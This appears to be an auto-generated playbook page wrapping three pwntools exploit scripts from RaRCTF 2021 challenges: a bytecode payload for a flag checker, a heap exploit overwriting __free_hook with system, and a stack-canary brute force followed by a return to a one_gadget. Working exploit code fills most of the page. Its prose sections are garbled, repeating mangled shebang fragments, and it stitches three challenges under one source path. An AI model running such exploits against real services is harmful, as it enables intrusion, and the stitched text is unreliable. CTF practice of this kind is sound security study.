# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-72EDD6630ECA08C4`
> Repository: nobodyisnobody/write-ups
> Original path: RaRCTF.2021/pwn/boring-flag-runner/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RaRCTF.2021/pwn/boring-flag-runner/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** RaRCTF.2021
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- onegadgets = one_gadget('libc.so.6') host, port = "127.0.0.1", "1337"

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- onegadgets = one_gadget('libc.so.6') host, port = "127.0.0.1", "1337"

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- onegadgets = one_gadget('libc.so.6') host, port = "127.0.0.1", "1337"

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.terminal = ['xfce4-terminal', '--title=GDB-Pwn', '--zoom=0', '--geometry=128x98+1100+0', '-e']
context.log_level = 'info'

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]
#onegadgets = one_gadget('libc.so.6')

exe = ELF('./boring-flag-checker.patched')
libc = ELF('./libc.so.6')

rop = ROP(exe)

host, port = "{target_ip}", "20983"
#host, port = "127.0.0.1", "1337"

payload = b''
for i in range(0x138):
  payload += b'\x00'
for i in range(0xce):
  payload += b'\x07'
payload += b'\x00'
for i in range(0xfc):
  payload += b'\x07'
payload += b'\x00'
for i in range(0xc):
  payload += b'\x07'

if args.LOCAL:
  f = open('prog.bin', 'wb')
  f.write(payload)
  f.close()

if args.REMOTE:
  p = remote(host,port)
  p.sendlineafter('program: ', payload)

else:
  if args.GDB:
    p = gdb.debug([exe.path, 'prog.bin'], gdbscript = '''
    source ~/gdb.plugins/gef/gef.py
    tbreak main
    c
    pie breakpoint *0x15d1
    pie breakpoint *0x16ad
    c
     ''')
  else:
    p = process([exe.path, 'prog.bin'])

p.sendline('ls 1>&2;cat flag* 1>&2;')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

-*- coding: utf-8 -*- host, port = "127.0.0.1", "1337"

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
7#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.terminal = ['xfce4-terminal', '--title=GDB-Pwn', '--zoom=0', '--geometry=128x98+1100+0', '-e']
context.log_level = 'info'

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

exe = ELF('./emoji')
libc = ELF('./libc.so.6')
rop = ROP(exe)

host, port = "{target_ip}", "32994"
#host, port = "127.0.0.1", "1337"

def add_emoji(title,emoji,data, big=0):
  if (big==1):
    p.sendlineafter('> ', '0'*5000+'1')
  else:
    p.sendlineafter('> ', '1')
  p.sendafter('title: ', title)
  p.sendafter('emoji: ', chr(emoji)+data)

def read_emoji(index):
  p.sendlineafter('> ', '2')
  p.sendlineafter('index to read: ', str(index))

def delete_emoji(index):
  p.sendlineafter('> ', '3')
  p.sendlineafter('index to delete: ', str(index))

def collect_garbage():
  p.sendlineafter('> ', '4')

if args.REMOTE:
  p = remote(host,port)
else:
  if args.GDB:
    p = gdb.debug([exe.path], gdbscript = '''
    source ~/gdb.plugins/gef/gef.py
    tbreak main
    c
    pie breakpoint *0x1672
    c
     ''')
  else:
    p = process(exe.path)

if args.GDB:
  pause()

for i in range(10):
  add_emoji('A',0xf0, 'BBB')

for i in range(10):
  delete_emoji(i)

collect_garbage()

add_emoji('X',0xf8, '000\xd8', 1)
read_emoji(0)

p.recvuntil('Title: ',drop=True)
libc.address = u64(p.recvuntil('\n', drop=True).ljust(8,b'\x00')) - 0x1ebbf0
print('libc base = {:#x}'.format(libc.address))

add_emoji('A',0xf0, '000')
read_emoji(1)
p.recvuntil('Title: ',drop=True)
heap_base = u64(p.recvuntil('\n', drop=True).ljust(8,b'\x00')) - 0x1541
print('heap base = {:#x}'.format(heap_base))

fake = b'A'*0x58+p64(0x91)+p64(libc.symbols['__free_hook'])

add_emoji(fake,0xf0, '000')
add_emoji('C',0xfc, '000'+p16((heap_base + 0x15f0 ) & 0xffff))

delete_emoji(1)
delete_emoji(2)
delete_emoji(3)
collect_garbage()

fake2 = p64(0)*5+ p64(0x21) + p64(heap_base+0x16c0) + p64(libc.address+0x1ebbf0) + p64(0x20) +p64(0x90) +p64(libc.symbols['__free_hook'])
add_emoji(fake2,0xf0, '000')

add_emoji('/bin/sh',0xf0, '000')
add_emoji('/bin/sh',0xf0, '000')
add_emoji(p64(libc.symbols['system']),0xf0, '000')

delete_emoji(3)
collect_garbage()

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.terminal = ['xfce4-terminal', '--title=GDB-Pwn', '--zoom=0', '--geometry=128x98+1100+0', '-e']
context.log_level = 'error'

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

exe = ELF('./guess')
libc = ELF('./libc.so.6')

rop = ROP(exe)

def bf_canary():
  canary = b''
  offset = 0x20
  i = 0
  while (True):
    for j in range(256):
      p.sendlineafter('(0-7)? ', str(offset))
      p.sendlineafter('guess: ', str(j))
      answer = p.recvline()
      if b'got it' in answer:
        canary += p8(j)
        print('canary = '+hexdump(canary))
        i += 1
        offset +=1
        if (i>7):
          return(canary)

def bf_libc():
  temp = b''
  offset = 0x30
  i = 0
  while (True):
    for j in range(256):
      p.sendlineafter('(0-7)? ', str(offset))
      p.sendlineafter('guess: ', str(j))
      answer = p.recvline()
      if b'got it' in answer:
        temp += p8(j)
        print('libc = '+hexdump(temp))
        i += 1
        offset +=1
        if (i>7):
          return(temp)

host, port = "{target_ip}" ,"46674"

p = remote(host,port)

canary = bf_canary()

# first do a ret2main
payload = b'A'*0x18 + canary +p64(0xdeadbeef)+p8(0x99)
p.sendafter('game? ', payload)

leak = u64(bf_libc())
libc.address = leak - 0x270b3
print('libc base = '+hex(libc.address))

# then now that we know libc base ret2 onegadget
onegadgets = one_gadget('libc.so.6', libc.address)
payload = b'A'*0x18 + canary + p64(0xdeadbeef)+ p64(onegadgets[0])
p.sendafter('game? ', payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `RaRCTF.2021/pwn/boring-flag-runner/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RaRCTF.2021/pwn/boring-flag-runner/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RaRCTF.2021/pwn/emoji/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RaRCTF.2021/pwn/guessing/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
